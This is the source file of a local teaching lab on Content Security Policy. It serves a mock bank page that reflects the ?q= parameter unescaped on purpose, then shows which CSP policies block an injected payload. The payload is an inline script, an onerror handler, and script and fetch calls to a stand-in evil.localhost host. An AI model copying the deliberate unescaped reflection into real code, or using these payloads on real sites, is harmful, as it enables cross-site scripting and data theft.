// The CSP lab for ../../02-csp.md.
// Run:  npm start   (nothing to install)
// Then open http://bank.localhost:3002
//
// The page has an XSS bug on purpose: ?q= is pasted into it unescaped. CSP
// is the safety net, so the question is what each policy still stops.

const crypto = require("node:crypto");
const { serve, body, form, esc, send, json, redirect, controls, applyControls, layout, time } = require("../common");

const BANK = "http://bank.localhost:3002";
const EVIL = "http://evil.localhost:4002";

// Our own inline script. Its hash is worked out from this exact text, so
// changing even a space breaks the 'sha256-…' policy below.
const OWN_INLINE = `mark("own-inline")`;
const OWN_HASH = "sha256-" + crypto.createHash("sha256").update(OWN_INLINE).digest("base64");

// Every policy also reports to /csp-report, so each violation shows up in
// the log at the bottom of the page.
const POLICIES = {
  none: { label: "No CSP", policy: () => null },
  self: { label: "script-src 'self'", policy: () => "script-src 'self'" },
  unsafeInline: { label: "script-src 'self' 'unsafe-inline'", policy: () => "script-src 'self' 'unsafe-inline'" },
  nonce: { label: "script-src 'self' 'nonce-…' (a new nonce on every response)", policy: (n) => `script-src 'self' 'nonce-${n}'` },
  hash: { label: "script-src 'self' 'sha256-…' (the hash of our one inline script)", policy: () => `script-src 'self' '${OWN_HASH}'` },
  locks: { label: "script-src 'self' 'unsafe-inline'; connect-src 'self' (the second lock)", policy: () => "script-src 'self' 'unsafe-inline'; connect-src 'self'" },
  reportOnly: { label: "Report-Only, with the nonce policy: logs violations, blocks nothing", policy: (n) => `script-src 'self' 'nonce-${n}'`, reportOnly: true },
};
const SCHEMA = [{ key: "policy", label: "Policy", options: Object.entries(POLICIES).map(([k, p]) => [k, `<code>${esc(p.label)}</code>`]) }];
const settings = { policy: "none" };

// The injected payload: an inline script, an on* attribute, and a script
// file from another site. The inline one also tries to fetch() from the
// other site, which is what connect-src is for.
const PAYLOAD = [
  `<script>mark("inj-inline"); fetch("${EVIL}/ping", { mode: "no-cors" }).then(() => mark("inj-fetch"), () => mark("inj-fetch", "blocked"))</script>`,
  `<img src=x onerror="mark('inj-attr')">`,
  `<script src="${EVIL}/evil.js"></script>`,
].join("\n");

const CHECKS = [
  ["own-inline", "Our inline <script> (it carries the nonce)"],
  ["own-attr", "Our inline onerror attribute"],
  ["inj-inline", "Injected inline <script>"],
  ["inj-attr", "Injected onerror attribute"],
  ["inj-src", "Injected <script src> from evil.localhost"],
  ["inj-fetch", "Injected fetch() to evil.localhost"],
];

let reports = [];

// ---------------------------------------------------------------- the bank

function page(req, res, url) {
  const q = url.searchParams.get("q");
  const nonce = crypto.randomBytes(16).toString("base64");
  const p = POLICIES[settings.policy];
  const policy = p.policy(nonce);
  const header = p.reportOnly ? "content-security-policy-report-only" : "content-security-policy";
  const headers = policy ? { [header]: policy + "; report-uri /csp-report" } : {};
  const rows = CHECKS.map(([id, label]) => `<tr><td>${esc(label)}</td><td id="${id}" class="bad">${q || !id.startsWith("inj") ? "didn't run" : "not injected"}</td></tr>`).join("");

  // /app.js loads first and defines mark(), so every check below can report.
  // 'self' allows it under every policy here.
  send(res, layout({
    site: "bank",
    brand: "Mini Bank",
    origin: BANK,
    title: "CSP lab",
    nonce,
    headExtra: `<script src="/app.js"></script>`,
    body: `
<div class="card">
  <h2>What ran on this page</h2>
  <table>${rows}</table>
  <p>${q ? `<a href="/">Reload without the payload</a>` : `<a href="/?q=${encodeURIComponent(PAYLOAD)}">Reload with the injected payload</a>`} · <a href="">Reload</a></p>
</div>
<div class="card">
  <h3>The header on this response</h3>
  <pre>${policy ? esc(`${header === "content-security-policy" ? "Content-Security-Policy" : "Content-Security-Policy-Report-Only"}: ${policy}; report-uri /csp-report`) : "(no CSP header)"}</pre>
  <p class="muted">Reload and the nonce changes. The hash of <code>${esc(OWN_INLINE)}</code> never does.</p>
</div>
${controls(SCHEMA, settings)}
<div class="card">
  <h3>Violation reports the browser sent to /csp-report</h3>
  <div id="live"></div>
  <form method="post" action="/csp-report/clear"><button class="ghost">Clear</button></form>
</div>
<div class="card">
  <h3>The injected payload</h3>
  <pre>${esc(PAYLOAD)}</pre>
  ${q ? `<p class="muted">It's pasted into the page right here, unescaped:</p>\n${q}` : ""}
</div>
<script nonce="${nonce}">${OWN_INLINE}</script>
<img src="/missing.png" onerror="mark('own-attr')" alt="" hidden>`,
  }), headers);
}

function liveReports() {
  if (!reports.length) return `<p class="muted">None yet.</p>`;
  const rows = reports.map((r) => `<tr><td>${r.time}</td><td>${esc(r.mode)}</td><td>${esc(r.directive)}</td><td>${esc(r.blocked)}</td></tr>`).join("");
  return `<table><tr><th>Time</th><th>Mode</th><th>Directive</th><th>Blocked</th></tr>${rows}</table>`;
}

serve("bank", 3002, async (req, res, url) => {
  if (url.pathname === "/") return page(req, res, url);
  if (url.pathname === "/app.js") {
    res.writeHead(200, { "content-type": "text/javascript" });
    // The report log refreshes from here too: an inline script would be
    // blocked by half the policies on this page.
    return res.end(`function mark(id, result = "ran") {
  const run = () => { const cell = document.getElementById(id); cell.textContent = result; cell.className = result === "ran" ? "ok" : "bad"; };
  document.readyState === "loading" ? document.addEventListener("DOMContentLoaded", run) : run();
}
setInterval(async () => {
  const r = await fetch("/live");
  document.getElementById("live").innerHTML = await r.text();
}, 1000);`);
  }
  if (url.pathname === "/csp-report" && req.method === "POST") {
    const r = JSON.parse((await body(req)) || "{}")["csp-report"] || {};
    reports.unshift({ time: time(), mode: r.disposition || "", directive: r["violated-directive"] || "", blocked: r["blocked-uri"] || "" });
    reports = reports.slice(0, 15);
    res.writeHead(204);
    return res.end();
  }
  if (url.pathname === "/csp-report/clear" && req.method === "POST") {
    reports = [];
    return redirect(res, "/");
  }
  if (url.pathname === "/live") return send(res, liveReports());
  if (url.pathname === "/controls" && req.method === "POST") {
    applyControls(SCHEMA, settings, await form(req));
    reports = [];
    return redirect(res, "/");
  }
  send(res, "Not found", {}, 404);
});

// ---------------------------------------------------------------- evil

// The other site only hosts the script file and the address that the
// injected fetch() calls. /ping sends nothing back.
serve("evil", 4002, (req, res, url) => {
  if (url.pathname === "/evil.js") {
    res.writeHead(200, { "content-type": "text/javascript" });
    return res.end(`mark("inj-src");`);
  }
  if (url.pathname === "/ping") {
    res.writeHead(204);
    return res.end();
  }
  send(res, `This server only hosts /evil.js and /ping for the CSP lab at <a href="${BANK}">${BANK}</a>.`);
});
